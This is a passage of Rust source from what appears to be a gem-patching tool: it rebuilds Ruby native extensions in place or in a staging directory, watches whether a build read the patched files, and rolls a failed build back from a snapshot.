/// sees a read whatever the mount options: CI runners and container hosts
/// are often mounted `noatime`, where an access time says nothing.
#[cfg(target_os = "linux")]
struct OpenWatch(std::os::fd::OwnedFd);

#[cfg(target_os = "linux")]
impl OpenWatch {
    /// A watch on every one of `paths`, or none at all: a file that cannot
    /// be watched could be the one the build reads.
    fn on(paths: &[PathBuf]) -> Option<OpenWatch> {
        use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
        use std::os::unix::ffi::OsStrExt;
        // SAFETY: a plain syscall; the fd it returns is owned from here on.
        let raw = unsafe { libc::inotify_init1(libc::IN_NONBLOCK | libc::IN_CLOEXEC) };
        if raw < 0 {
            return None;
        }
        // SAFETY: `raw` is a fresh fd nothing else holds.
        let fd = unsafe { OwnedFd::from_raw_fd(raw) };
        for path in paths {
            let c_path = std::ffi::CString::new(path.as_os_str().as_bytes()).ok()?;
            // SAFETY: `c_path` is a NUL-terminated string that outlives the call.
            let watch = unsafe {
                libc::inotify_add_watch(
                    fd.as_raw_fd(),
                    c_path.as_ptr(),
                    libc::IN_OPEN | libc::IN_ACCESS,
                )
            };
            if watch < 0 {
                return None;
            }
        }
        Some(OpenWatch(fd))
    }

    /// Whether any watched file was opened, read or replaced since the
    /// watch was set (a replaced file ends its watch, which is an event
    /// too: nothing is concluded about a file that is no longer the one
    /// watched).
    fn fired(&self) -> bool {
        use std::os::fd::AsRawFd;
        let mut events = [0u8; 4096];
        // SAFETY: the buffer is valid for `events.len()` bytes; the fd is
        // non-blocking, so a queue with no event returns at once.
        let read =
            unsafe { libc::read(self.0.as_raw_fd(), events.as_mut_ptr().cast(), events.len()) };
        read > 0
    }
}

/// What tells, after a build, whether it read any of a record's build
/// inputs ([`watch_inputs`]).
struct InputWatch {
    /// The record's build inputs that are files under the gem dir (one the
    /// record deletes is not there to read).
    inputs: Vec<String>,
    /// Those given the access time [`unread_time`].
    marked: Vec<String>,
    #[cfg(target_os = "linux")]
    opens: Option<OpenWatch>,
}

/// Start watching the record's build inputs under `gem_dir` for a read,
/// right before a build of them: a kernel watch where there is one
/// ([`OpenWatch`]), and an access time in the past everywhere, for the
/// filesystems that record reads.
fn watch_inputs(gem_dir: &Path, scope: &NativeScope) -> InputWatch {
    let inputs: Vec<String> = scope
        .inputs
        .iter()
        .map(|key| normalize_file_path(key).to_string())
        .filter(|rel| is_safe_relative_subpath(rel) && is_real_file(&gem_dir.join(rel)))
        .collect();
    let marked = inputs
        .iter()
        .filter(|rel| mark_unread(&gem_dir.join(rel)))
        .cloned()
        .collect();
    // After the marks: setting one opens the file.
    #[cfg(target_os = "linux")]
    let opens = {
        let paths: Vec<PathBuf> = inputs.iter().map(|rel| gem_dir.join(rel)).collect();
        (!paths.is_empty()).then(|| OpenWatch::on(&paths)).flatten()
    };
    InputWatch {
        inputs,
        marked,
        #[cfg(target_os = "linux")]
        opens,
    }
}

/// The build inputs of a record that a build which has just exited cleanly
/// did not read, when it read NONE of them and that can be told (`watch`:
/// [`watch_inputs`]'s, set on `gem_dir` before the build; `probe_dir`: a
/// writable dir on the same filesystem).
///
/// A compiler reads what it compiles, and a build script reads the patch
/// files it applies. A build that opened none of the files the patch
/// changes compiled the same code it would have without them: the gem is
/// set up not to build that part of itself (the packed library of a gem
/// built against the system's copy), and the patch is not in what Ruby
/// loads. One read is enough to pass: the classification of inputs is
/// broad on purpose, and a build does not read every file a record
/// carries (a manifest listing the files it adds).
///
/// `None` wherever a read leaves no trace (no kernel watch, and a
/// filesystem that records no access): nothing is concluded from silence.
fn unread_inputs(gem_dir: &Path, watch: &InputWatch, probe_dir: &Path) -> Option<Vec<String>> {
    #[cfg(target_os = "linux")]
    if let Some(opens) = &watch.opens {
        return (!opens.fired()).then(|| watch.inputs.clone());
    }
    // Every input must have taken the mark: one that did not may be the
    // one the build read.
    if watch.inputs.is_empty() || watch.marked.len() != watch.inputs.len() {
        return None;
    }
    let read_any = watch
        .marked
        .iter()
        .any(|rel| accessed(&gem_dir.join(rel)) != Some(unread_time()));
    if read_any || !records_reads(probe_dir) {
        return None;
    }
    Some(watch.inputs.clone())
}

/// What is said of a build that read none of the record's build inputs,
/// after a message that has just listed them.
const NOT_READ: &str = "the build exited cleanly without reading any of those files, so nothing \
                        of the patch is compiled into the extension: this install's build does \
                        not use them. A gem set up to build against the system's copy of a \
                        library it packs (`--use-system-libraries`) does this to a patch for the \
                        packed copy (what the install runs is then the operating system's \
                        library, and updating that package is what fixes it), and so does a gem \
                        whose build downloads the binary it runs";

/// What is said of a build that exited cleanly and left no compiled file.
const NOTHING_BUILT: &str = "the build exited cleanly and left no compiled file to put where \
                             Ruby loads it: what this gem runs is not a product of its extension \
                             build (a gem whose build downloads the binary it runs, or leaves one \
                             outside the extension dir, does this)";

/// Why [`rebuild`] left the copy's previous build in place.
#[derive(Debug)]
enum NotRebuilt {
    /// The build failed, or what it made could not be kept: the diagnostic.
    Failed(String),
    /// The build exited cleanly and showed that this install compiles
    /// nothing of the record: it read none of the record's build inputs
    /// ([`unread_inputs`]), or it left no compiled file at all. The reason,
    /// as a clause.
    NotOfPatch(String),
}

impl NotRebuilt {
    fn into_detail(self) -> String {
        match self {
            NotRebuilt::Failed(detail) | NotRebuilt::NotOfPatch(detail) => detail,
        }
    }
}

/// Whether a build that has just exited left compiled code: an artifact in
/// the extension dir, or a changed file in the gem's own tree that Ruby
/// could load.
fn left_compiled_code(probe: &Probe, changes: &TreeChanges) -> bool {
    let dlext = probe.facts.as_ref().map(|facts| facts.dlext.as_str());
    !artifact_rels(&probe.extension_dir).is_empty()
        || changes
            .replaced
            .iter()
            .chain(&changes.created)
            .any(|rel| is_loadable(rel, &probe.require_paths, dlext))
}

/// Why a build that exited cleanly is not one of the sources on disk, when
/// that shows in the files it left: `None` when nothing does.
///
/// A build run over an installed tree finds the products of the install
/// there, and one that takes them for current compiles nothing (a Rakefile
/// whose library task does not depend on the C sources). `removed` are the
/// products taken out of its way beforehand, each of which it must have
/// made again. With none known, a gem that keeps a shared library in its
/// own tree must show compiled code from the build: an artifact in the
/// extension dir, or a changed file in the tree that Ruby could load. (A
/// gem with no library in its tree and none in its extension dir compiles
/// nothing on this platform, and there is nothing stale for Ruby to load.)
fn stale_build(
    copy: &GemCopy,
    probe: &Probe,
    removed: &[String],
    snapshot: &TreeSnapshot,
    changes: &TreeChanges,
) -> Option<String> {
    let missing: Vec<&str> = removed
        .iter()
        .filter(|rel| !is_real_file(&copy.gem_dir.join(rel)))
        .map(String::as_str)
        .collect();
    if !missing.is_empty() {
        return Some(format!(
            "the build exited cleanly but did not make {} again, which the gem's build from \
             its source gem leaves in the gem's own tree",
            missing.join(", ")
        ));
    }
    if !removed.is_empty() {
        return None;
    }
    let dlext = probe.facts.as_ref().map(|facts| facts.dlext.as_str());
    let keeps_library = snapshot
        .files
        .keys()
        .any(|rel| is_library_name(leaf_of(rel), dlext));
    (keeps_library && !left_compiled_code(probe, changes)).then(|| {
        "the build exited cleanly but compiled nothing: it left no artifact in the extension \
         dir and changed no file of the gem's own tree that Ruby loads, so the gem still runs \
         the library that was there (a build script that takes the library it finds for \
         current does this)"
            .to_string()
    })
}

/// Rebuild `copy`'s extension from the sources on disk with `probe.ruby`,
/// in its installed tree, as close to a fresh install's as `seen` (what
/// the build of its source gem showed, [`StageFailure::InTree`]) lets it
/// be made. The files of the tree that build is known to make are taken
/// out of the build's way, as a fresh install has none of them, so a build
/// that would take them for current makes them again. The files the gem
/// ships that the tree no longer holds are put back for it ([`give_back`]),
/// so a build script that uses one up can run again (#2106); those the
/// build leaves as they were are taken away after it, whether it finished
/// or not.
///
/// The gem's own tree is snapshotted first ([`TreeSnapshot`]). What a
/// finished build replaced or added there is backed up with the original
/// build and attested by the marker like the extension dir's artifacts.
/// On failure every build product, in the extension dir and in the gem's
/// tree, is put back as it was; `Err` says why ([`NotRebuilt`]). A build
/// that exits cleanly without building the sources fails too
/// ([`stale_build`]): that holds for a rollback's rebuild of the restored
/// sources as for a patch's. So does a build of a record (`files`) that
/// shows this install compiles nothing of it
/// ([`NotRebuilt::NotOfPatch`]): the previous build is what the copy keeps.
async fn rebuild(
    copy: &GemCopy,
    probe: &Probe,
    scope: &NativeScope,
    files: &HashMap<String, PatchFileInfo>,
    env: &RubyEnv,
    back_up: bool,
    seen: &SeenInStage,
) -> Result<(), NotRebuilt> {
    // A backup this rebuild made is dropped again when the build does not
    // land: the install-time build is back in place, so the copy is as it
    // was before the run.
    let drop_new_backup = |copy: &GemCopy, made: bool| {
        if made {
            let _ = remove_dir_if_exists(&copy.gem_dir.join(BACKUP_DIR));
        }
    };
    // The record's files are the patch's to write and put back, not the
    // build's.
    let left: Vec<String> = files
        .keys()
        .map(|key| normalize_file_path(key).to_string())
        .collect();
    let (aside, made_backup, snapshot, removed, given) = {
        let (copy, probe) = (copy.clone(), probe.clone());
        let (stale, used_up) = (seen.created.clone(), seen.used_up.clone());
        crate::utils::fs::run_blocking(move || {
            let made = if back_up {
                back_up_original(&copy, &probe, &[])
                    .map_err(|e| format!("could not back up the original extension build: {e}"))?
            } else {
                false
            };
            let aside = match set_aside(&copy, &probe) {
                Ok(aside) => aside,
                Err(e) => {
                    drop_new_backup(&copy, made);
                    return Err(format!(
                        "could not move the current extension build aside: {e}"
                    ));
                }
            };
            // Under the parked build's lock, and only files the snapshot
            // holds are removed: each can be put back.
            let prepared = snapshot_tree(&copy, &probe.extension_dir, &left).and_then(|snapshot| {
                let mut removed = Vec::new();
                for rel in stale {
                    if snapshot.files.contains_key(&rel) {
                        std::fs::remove_file(copy.gem_dir.join(&rel))?;
                        removed.push(rel);
                    }
                }
                Ok((snapshot, removed))
            });
            // What is written here is in no snapshot: the undo of a failed
            // build removes it. Files that cannot be written (a full
            // disk) leave the tree as it is, which is what the build ran
            // over before there was anything to give it.
            let prepared = prepared.map(|(snapshot, removed)| {
                let given = give_back(&copy, &snapshot, &used_up, &left).unwrap_or_default();
                (snapshot, removed, given)
            });
            match prepared {
                Ok((snapshot, removed, given)) => Ok((aside, made, snapshot, removed, given)),
                Err(e) => {
                    // The parked build stays where it is when the tree
                    // cannot be put back: the next run tries again.
                    // (A snapshot that cannot be probed is not taken for
                    // none: files may be gone from the tree by now.)
                    let snapshot_dir = tree_snapshot_path(&probe.extension_dir);
                    let undone = match try_entry_type(&snapshot_dir) {
                        Ok(Some(kind)) if kind.is_dir() => restore_tree(&copy, &snapshot_dir),
                        Ok(_) => Ok(()),
                        Err(e) => Err(e),
                    };
                    let undone = undone.and_then(|()| put_back(&copy, &probe, aside));
                    if undone.is_ok() {
                        drop_new_backup(&copy, made);
                    }
                    Err(format!(
                        "could not keep a copy of the gem's files to build over: {e}"
                    ))
                }
            }
        })
        .await
        .map_err(NotRebuilt::Failed)?
    };
    // Nothing reads the tree between here and the check after the build
    // but the build. A rebuild without record files (a rollback's, of the
    // original sources) has no patch to look for.
    let watch = if files.is_empty() {
        None
    } else {
        let (gem_dir, scope) = (copy.gem_dir.clone(), scope.clone());
        Some(crate::utils::fs::run_blocking(move || watch_inputs(&gem_dir, &scope)).await)
    };
    let from = if files.is_empty() {
        "the sources in the installed gem"
    } else {
        "the patched sources in the installed gem"
    };
    let built = run_build(probe, RubyRun::Build(probe), copy, env, from).await;
    let (copy, probe, scope, files) = (copy.clone(), probe.clone(), scope.clone(), files.clone());
    crate::utils::fs::run_blocking(move || {
        // A build whose record cannot be written is undone like a failed
        // one: an unrecorded build would never be attested, and the caller
        // puts the original sources back. So is one that exits cleanly
        // without an extension dir: the old one was moved aside for it.
        let committed = match built {
            Ok(_) if !probe.extension_dir.is_dir() => Err(NotRebuilt::Failed(format!(
                "the build exited cleanly but left no extension in {}",
                probe.extension_dir.display()
            ))),
            Ok(_) => {
                // Before anything else reads the tree.
                let unread = watch
                    .as_ref()
                    .and_then(|watch| unread_inputs(&copy.gem_dir, watch, &snapshot.dir));
                // What the build left of the files it was given is no
                // change it made.
                take_away(&copy, &given);
                let changes = tree_changes(&copy, &snapshot);
                let stale = stale_build(&copy, &probe, &removed, &snapshot, &changes);
                match (stale, unread) {
                    // A build that took the products it found for current
                    // read nothing either, and a fresh build would: that
                    // is the failure to name.
                    (Some(why), _) => Err(NotRebuilt::Failed(why)),
                    (None, Some(_)) => Err(NotRebuilt::NotOfPatch(NOT_READ.to_string())),
                    // A record's build that leaves no compiled code has
                    // nothing for the record to be in (#2144). A rollback's
                    // (no record) leaves the gem as its install did.
                    (None, None)
                        if !files.is_empty()
                            && removed.is_empty()
                            && !left_compiled_code(&probe, &changes) =>
                    {
                        Err(NotRebuilt::NotOfPatch(NOTHING_BUILT.to_string()))
                    }
                    // The backup learns of the tree's changes before the
                    // marker says the build is done: a run that dies in
                    // between is undone from the snapshot.
                    (None, None) => back_up_tree_changes(&copy, &snapshot, &removed, &changes)
                        .and_then(|()| {
                            let in_tree = in_tree_artifacts(&copy, &probe, &removed, &changes);
                            commit_build(&copy, &probe, &scope, &files, &aside, &in_tree)
                        })
                        .map_err(|e| {
                            NotRebuilt::Failed(format!(
                                "the extension built, but its build record could not be \
                                 written: {e}"
                            ))
                        }),
                }
            }
            Err(diagnostic) => Err(NotRebuilt::Failed(diagnostic)),
        };
        let why = match committed {
            Ok(()) => {
                let _ = remove_dir_if_exists(&snapshot.dir);
                return Ok(());
            }
            Err(why) => why,
        };
        // The gem's own tree first, while the parked build still says a
        // rebuild is under way: if it cannot be put back, the parked build
        // stays, and the next run tries again from the snapshot.
        let undone = restore_tree(&copy, &snapshot.dir)
            .map(|()| {
                // The files went with the restore; the dirs made for them
                // are left to go.
                take_away(&copy, &given);
            })
            .and_then(|()| put_back(&copy, &probe, aside));
        match undone {
            Ok(()) => {
                drop_new_backup(&copy, made_backup);
                Err(why)
            }
            // A copy whose previous build is not back is a failure,
            // whatever the build showed.
            Err(e) => Err(NotRebuilt::Failed(format!(
                "{}\n(the previous build could not be put back: {e}; run `gem pristine {} \
                 --extensions` to rebuild it)",
                why.into_detail(),
                gem_name_of(&copy.full_name)
            ))),
        }
    })
    .await
}

/// `<home>/.socket-patch-build/<full_name>`: where a rebuild of `copy` from
/// its source gem is staged.
fn stage_root(copy: &GemCopy) -> PathBuf {
    copy.home.join(BUILD_STAGE_DIR).join(&copy.full_name)
}

/// The stage dirs of `copy`, `<home>/.socket-patch-build` and the
/// `<full_name>` dir inside it, when each is a real directory or not there
/// at all. The gem tree can come from the repository being scanned, and a
/// stage is created, emptied and deleted by path: a link (or a file)
/// planted at either name would steer those writes and deletes into
/// whatever it points at. An entry that cannot be probed is no better: only
/// "not found" says nothing is there ([`ensure_dir_or_absent`]). `Err` says
/// which entry is in the way, and how. Every use of the stage goes through
/// here.
fn stage_dirs(copy: &GemCopy) -> Result<(PathBuf, PathBuf), String> {
    let parent = copy.home.join(BUILD_STAGE_DIR);
    let root = stage_root(copy);
    for dir in [&parent, &root] {
        ensure_dir_or_absent(dir).map_err(|e| format!("its stage directory {e}"))?;
    }
    Ok((parent, root))
}

/// The file a staged rebuild rewrites before each of its steps, in the
/// stage dir: where a directory cannot be locked, its age is what tells a
/// stage a run is still building in from one a dead run left.
const STAGE_HEARTBEAT: &str = "alive";

/// How long after its last heartbeat a stage that cannot be locked is
/// taken for dead: no step of a staged rebuild outlives [`BUILD_TIMEOUT`].
const UNLOCKED_STAGE_AGE: Duration = Duration::from_secs(BUILD_TIMEOUT.as_secs() + 5 * 60);

/// The error of a stage that cannot be locked and is too young to be told
/// from a live one ([`recovery_refusal`] words it).
const UNLOCKED_STAGE_IN_USE: &str = "a staged rebuild may still be running";

/// Whether the stage at `root`, which no lock vouches for, was last used
/// longer ago than any live step lasts.
fn unlocked_stage_is_dead(root: &Path) -> bool {
    let modified = |path: &Path| std::fs::symlink_metadata(path).and_then(|m| m.modified());
    let newest = [modified(&root.join(STAGE_HEARTBEAT)), modified(root)]
        .into_iter()
        .flatten()
        .max();
    match newest.map(|at| at.elapsed()) {
        // A clock that ran backwards says nothing: not provably dead.
        Some(Ok(age)) => age > UNLOCKED_STAGE_AGE,
        _ => false,
    }
}

/// Drop the stage a rebuild of `copy` left behind when its process was
/// interrupted or killed. Nothing of the installed copy is in a stage, so
/// one that is left is only disk space. `Err` of kind `WouldBlock`: a run
/// that is still alive holds it ([`lock_build_dir`]); or, where a
/// directory cannot be locked, it is not old enough to be provably dead
/// ([`unlocked_stage_is_dead`]). A link planted where the stage goes, or
/// an entry there that cannot be probed, is left alone, with whatever it
/// points at ([`stage_dirs`]).
fn sweep_stale_stage(copy: &GemCopy) -> std::io::Result<()> {
    sweep_stale_stage_with(copy, lock_build_dir)
}

/// [`sweep_stale_stage`], with the way a stage dir is locked.
fn sweep_stale_stage_with(
    copy: &GemCopy,
    lock: impl Fn(&Path) -> std::io::Result<Option<std::fs::File>>,
) -> std::io::Result<()> {
    let Ok((parent, root)) = stage_dirs(copy) else {
        return Ok(());
    };
    if is_real_dir(&root) {
        match lock(&root) {
            Ok(Some(_lock)) => crate::patch::copy_tree::force_remove_dir_all(&root)?,
            Ok(None) if unlocked_stage_is_dead(&root) => {
                crate::patch::copy_tree::force_remove_dir_all(&root)?
            }
            Ok(None) => {
                return Err(std::io::Error::new(
                    std::io::ErrorKind::WouldBlock,
                    UNLOCKED_STAGE_IN_USE,
                ))
            }
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
            Err(e) => return Err(e),
        }
    }
    // Gone with its last stage; a dir that still holds one stays.
    let _ = std::fs::remove_dir(parent);
    Ok(())
}

/// The stage of one rebuild from a source gem, held (an advisory lock on
/// its dir) for as long as the value lives.
struct Stage {
    root: PathBuf,
    /// The stage gem home, `<root>/home`: RubyGems unpacks, builds and
    /// installs the build's missing dependencies here, and nowhere else.
    home: PathBuf,
    _lock: Option<std::fs::File>,
}

impl Stage {
    /// Say the stage is in use, before a step that may take a while
    /// ([`STAGE_HEARTBEAT`]). Best effort.
    fn beat(&self) {
        let _ = std::fs::write(self.root.join(STAGE_HEARTBEAT), b"");
    }
}

/// Open an empty stage for `copy` inside its gem home. `Err` says why the
/// build cannot be staged there: [`StageFailure::Busy`] when a run that is
/// still alive holds it, else [`StageFailure::NoStage`].
fn open_stage(copy: &GemCopy) -> Result<Stage, StageFailure> {
    // The stage is emptied and written under the gem home. A link planted
    // where it goes would move both somewhere else.
    let (parent, root) = stage_dirs(copy).map_err(StageFailure::NoStage)?;
    let failed = |e: std::io::Error| {
        if e.kind() == std::io::ErrorKind::WouldBlock {
            StageFailure::Busy(recovery_refusal(copy, &e))
        } else {
            StageFailure::NoStage(format!(
                "a build could not be staged in {}: {e}",
                parent.display()
            ))
        }
    };
    sweep_stale_stage(copy).map_err(failed)?;
    let home = root.join("home");
    std::fs::create_dir_all(&home).map_err(failed)?;
    let lock = lock_build_dir(&root).map_err(failed)?;
    let stage = Stage {
        root,
        home,
        _lock: lock,
    };
    stage.beat();
    Ok(stage)
}

/// Remove `stage`, and the stage dir of the gem home when that left it
/// empty. Best effort: a stage that stays is swept by the next run.
async fn close_stage(stage: Stage, copy: &GemCopy) {
    let copy = copy.clone();
    crate::utils::fs::run_blocking(move || {
        // By the same guarded names it was opened under.
        if let Ok((parent, root)) = stage_dirs(&copy) {
            if root == stage.root {
                let _ = crate::patch::copy_tree::force_remove_dir_all(&root);
            }
            let _ = std::fs::remove_dir(parent);
        }
    })
    .await;
}

/// The fields after the key of every `<key>\t…` line of a Ruby run's
/// output.
fn tagged_lines<'s>(stdout: &'s str, key: &str) -> Vec<Vec<&'s str>> {
    stdout
        .lines()
        .filter_map(|line| {
            let mut fields = line.split('\t');
            (fields.next()? == key).then(|| fields.collect())
        })
        .collect()
}

/// A source gem unpacked into a stage home.
#[derive(Debug, Clone, PartialEq, Eq)]
struct StagedGem {
    /// `<stage home>/gems/<full name>`: the gem's files, as the archive
    /// packs them.
    gem_dir: PathBuf,
    /// `<stage home>/specifications/<full name>.gemspec`.
    spec_path: PathBuf,
}

/// A staged gem whose extensions RubyGems built in the stage home.
#[derive(Debug, Clone, PartialEq, Eq)]
struct StagedBuild {
    gem: StagedGem,
    /// The extension dir the build filled:
    /// `<stage home>/extensions/<platform>/<abi>/<full name>`.
    extension_dir: PathBuf,
    /// That dir relative to the stage home.
    label: String,
}

/// Why a copy's extension was not built from its source gem. Whatever the
/// reason, nothing of the installed copy was touched: a gem RubyGems built
/// can still be rebuilt in place, from its own tree.
#[derive(Debug)]
enum StageFailure {
    /// Another run is building this gem in its stage right now. The one
    /// failure after which nothing else is tried.
    Busy(String),
    /// There is no archive to build from.
    NoArchive(String),
    /// The stage could not be opened in the gem home.
    NoStage(String),
    /// RubyGems could not unpack the archive as this gem.
    Unpack(String),
    /// The archive is not the installed copy's own source
    /// ([`prove_own_source`]).
    NotOwnSource(String),
    /// The record does not apply to the pristine source gem.
    Mismatch(String),
    /// A gem its build scripts depend on is not installed and could not be
    /// staged beside it.
    Dependencies(String),
    /// RubyGems' builder failed: the build's diagnostic.
    Build(String),
    /// The build read none of the record's build inputs ([`unread_inputs`]):
    /// it is no build of the patch, and neither would one of the installed
    /// tree be.
    NotRead,
    /// The build leaves what Ruby loads in the gem's own tree
    /// ([`in_tree_products`]), where a build staged elsewhere cannot stand
    /// in for it.
    InTree {
        products: Vec<String>,
        /// What the staged build showed that a build of the installed
        /// tree goes by.
        seen: SeenInStage,
    },
}

/// A file the source gem ships that the installed copy does not hold.
#[derive(Debug, Clone, PartialEq, Eq)]
struct ShippedFile {
    /// Its path in the gem dir, `/`-separated.
    rel: String,
    bytes: Vec<u8>,
    permissions: std::fs::Permissions,
    /// When the stage's copy was written: before the record's files were,
    /// in the stage and in the installed copy.
    modified: Option<std::time::SystemTime>,
}

/// What building a gem's source gem in a stage showed of its build, for a
/// build of the installed tree ([`rebuild`]) to go by. The default (no
/// staged build to learn from) changes nothing of that build.
#[derive(Debug, Default)]
struct SeenInStage {
    /// The files Ruby loads that the build made in the gem's own tree and
    /// the source gem does not ship ([`in_tree_products`]): a fresh
    /// install builds without them.
    created: Vec<String>,
    /// The files the source gem ships that the installed copy no longer
    /// holds ([`used_up_files`]): a fresh install builds with them.
    used_up: Vec<ShippedFile>,
}

/// The most bytes of [`used_up_files`] a run keeps while the staged build
/// runs. A gem that ships more than this and installs without it is built
/// in place from the tree as it is.
const USED_UP_LIMIT: u64 = 64 * 1024 * 1024;

/// The files of the pristine source gem unpacked at `staged` that the
/// copy at `installed` does not hold, with their content.
///
/// RubyGems installs every file of a gem, so one that is gone was taken
/// away after the install, as a rule by the gem's own build: a script that
/// renames a file it ships (argon2's `extconf.rb` makes `Makefile.real`
/// its `Makefile`), or one that deletes the sources it has compiled. That
/// build cannot run a second time over what it left, and the build of the
/// stage uses the staged files up the same way, so they are read before
/// it. All of them or none: a file that cannot be read, or more than
/// [`USED_UP_LIMIT`] in all, keeps nothing.
///
/// Each keeps the time the stage's copy was written, which is before the
/// record's files are written anywhere. A file given back with the time
/// of its writing would be newer than the patched sources, and a build
/// that makes one from the other (a parser the gem ships generated) would
/// take the shipped one for current.
fn used_up_files(installed: &Path, staged: &Path) -> Vec<ShippedFile> {
    let mut files = Vec::new();
    let mut total = 0u64;
    for rel in tree_files(staged) {
        if !is_safe_relative_subpath(&rel) || is_own_entry(&rel) {
            continue;
        }
        // Only a file that is not there is one the copy does not hold.
        if !matches!(try_entry_type(&installed.join(&rel)), Ok(None)) {
            continue;
        }
        let path = staged.join(&rel);
        // Its size before its bytes: one that is over the limit is not
        // read to find that out.
        let Ok(meta) = std::fs::symlink_metadata(&path) else {
            return Vec::new();
        };
        total = total.saturating_add(meta.len());
        if total > USED_UP_LIMIT {
            return Vec::new();
        }
        let Ok(bytes) = read_regular_to_bytes_sync(&path) else {
            return Vec::new();
        };
        files.push(ShippedFile {
            rel,
            bytes,
            permissions: meta.permissions(),
            modified: meta.modified().ok(),
        });
    }
    files
}

/// The files [`give_back`] wrote, and the dirs it made for them.
#[derive(Debug, Default)]
struct GivenBack {
    /// Gem-dir path → git-sha256 of what was written.
    files: Vec<(String, String)>,
    /// Deepest first.
    dirs: Vec<PathBuf>,
}

/// Write the files a fresh install of the gem would hold and `copy` does
/// not (`used_up`) into its tree, for an in-place build to find: after
/// `snapshot` was taken, so the undo of a failed build removes them
/// ([`restore_tree`]). A path the tree holds by now, one of the record's
/// (`left`), and one under a link in the gem dir (it would be written
/// through the link) are left alone. On `Err` nothing of it is left.
fn give_back(
    copy: &GemCopy,
    snapshot: &TreeSnapshot,
    used_up: &[ShippedFile],
    left: &[String],
) -> std::io::Result<GivenBack> {
    let mut given = GivenBack::default();
    let written = write_used_up(copy, snapshot, used_up, left, &mut given);
    // Deepest first, each once.
    given
        .dirs
        .sort_by_key(|dir| std::cmp::Reverse(dir.components().count()));
    given.dirs.dedup();
    match written {
        Ok(()) => Ok(given),
        Err(e) => {
            // Nothing has run since: every file listed is this call's,
            // whole or not.
            for (rel, _) in &given.files {
                let _ = std::fs::remove_file(copy.gem_dir.join(rel));
            }
            take_away(copy, &given);
            Err(e)
        }
    }
}

/// [`give_back`]'s writes, each listed in `given` before it is made.
fn write_used_up(
    copy: &GemCopy,
    snapshot: &TreeSnapshot,
    used_up: &[ShippedFile],
    left: &[String],
    given: &mut GivenBack,
) -> std::io::Result<()> {
    for file in used_up {
        let rel = &file.rel;
        if !is_safe_relative_subpath(rel)
            || is_own_entry(rel)
            || left.contains(rel)
            || snapshot.files.contains_key(rel)
        {
            continue;
        }
        let path = copy.gem_dir.join(rel);
        if crate::utils::containment::try_linked_level(&copy.gem_dir, &path)?.is_some()
            || try_entry_type(&path)?.is_some()
        {
            continue;
        }
        // The dirs that are made for it, to take away again with it.
        let mut made = Vec::new();
        let mut dir = path.parent();
        while let Some(parent) = dir.filter(|parent| *parent != copy.gem_dir) {
            if try_entry_type(parent)?.is_some() {
                break;
            }
            made.push(parent.to_path_buf());
            dir = parent.parent();
        }
        given.dirs.extend(made);
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent)?;
        }
        given
            .files
            .push((rel.clone(), compute_git_sha256_from_bytes(&file.bytes)));
        std::fs::write(&path, &file.bytes)?;
        if let Some(modified) = file.modified {
            // Before the permissions, which may not let it be opened.
            std::fs::OpenOptions::new()
                .write(true)
                .open(&path)?
                .set_modified(modified)?;
        }
        std::fs::set_permissions(&path, file.permissions.clone())?;
    }
    Ok(())
}

/// Take away what [`give_back`] wrote and the build left as it was: a
/// file of the gem that the installed copy did not hold before the build
/// is not left in it after. A file the build changed is the build's, and
/// stays. So does a dir that still holds something.
fn take_away(copy: &GemCopy, given: &GivenBack) {
    for (rel, hash) in &given.files {
        let path = copy.gem_dir.join(rel);
        if is_real_file(&path) && compute_file_git_sha256_sync(&path).ok().as_ref() == Some(hash) {
            let _ = std::fs::remove_file(&path);
        }
    }
    for dir in &given.dirs {
        // Fails on a dir that is not empty, which is the point.
        let _ = std::fs::remove_dir(dir);
    }
}

impl StageFailure {
    /// The failure as a clause of a message.
    fn describe(&self) -> String {
        match self {
            StageFailure::Busy(why)
            | StageFailure::NoArchive(why)
            | StageFailure::NoStage(why)
            | StageFailure::Dependencies(why) => why.clone(),
            StageFailure::Unpack(why) => format!("the archive could not be unpacked ({why})"),
            StageFailure::NotOwnSource(why) => {
                format!("the archive is not the installed gem's own source: {why}")
            }
            StageFailure::Mismatch(why) => {
                format!("the patch does not apply to the source gem: {why}")
            }
            StageFailure::Build(diagnostic) => {
                format!("the source gem did not build:\n{diagnostic}")
            }
            StageFailure::NotRead => NOT_READ.to_string(),
            StageFailure::InTree { products, .. } => format!(
                "the source gem's build leaves {} in the gem's own tree, which is where it is \
                 loaded from, and a build staged elsewhere cannot take its place",
                products.join(", ")
            ),
        }
    }
}

/// Unpack `archive` (the source gem `source`) into `stage` with the Ruby
/// that owns the copy. The archive must be that gem and declare
/// extensions; nothing of it is run. `Err` says why it cannot be the
/// source of a rebuild.
async fn unpack_in_stage(
    copy: &GemCopy,
    probe: &Probe,
    source: &GemId,
    archive: Vec<u8>,
    stage: &Stage,
    env: &RubyEnv,
) -> Result<StagedGem, String> {
    let full_name = source.full_name();
    let path = stage.root.join(format!("{full_name}.gem"));
    {
        let path = path.clone();
        crate::utils::fs::run_blocking(move || std::fs::write(path, archive))
            .await
            .map_err(|e| format!("it could not be staged: {e}"))?;
    }
    let run = RubyRun::Unpack {
        archive: &path,
        stage_home: &stage.home,
        full_name: &full_name,
    };
    stage.beat();
    let stdout = run_ruby(&probe.ruby, run, copy, env, UNPACK_TIMEOUT).await?;
    let unpacked = tagged_lines(&stdout, "sp_unpacked")
        .into_iter()
        .any(|fields| fields.first() == Some(&full_name.as_str()));
    let staged = StagedGem {
        gem_dir: stage.home.join("gems").join(&full_name),
        spec_path: stage
            .home
            .join("specifications")
            .join(format!("{full_name}.gemspec")),
    };
    if !unpacked || !is_real_dir(&staged.gem_dir) || !staged.spec_path.is_file() {
        return Err(format!(
            "{}: unreadable unpack output",
            probe.ruby.display()
        ));
    }
    Ok(staged)
}

/// Prove that the gem unpacked at `staged` is the installed copy's own
/// source, before anything of it is built: every file the two trees share
/// must be byte-identical. `Ok` is the number of files that agreed.
///
/// An archive is found by the gem's name and version (the home's `cache/`,
/// the registry), and a name does not say whose gem it is: a private gem
/// can share the name of a public one, and the lock that would tell them
/// apart is not always the one at the project root. The files do say. A
/// copy RubyGems built shares everything its build did not delete or
/// generate; a precompiled copy shares its Ruby files and the sources of
/// the binary it ships. A file of the record (`files`) may hold what the
/// record writes instead, and one that holds neither content is left to
/// the run's mismatch policy, as on the installed copy. Any other
/// difference, or no shared file at all, means this is not that gem.
fn prove_own_source(
    installed: &Path,
    staged: &Path,
    files: &HashMap<String, PatchFileInfo>,
) -> Result<usize, String> {
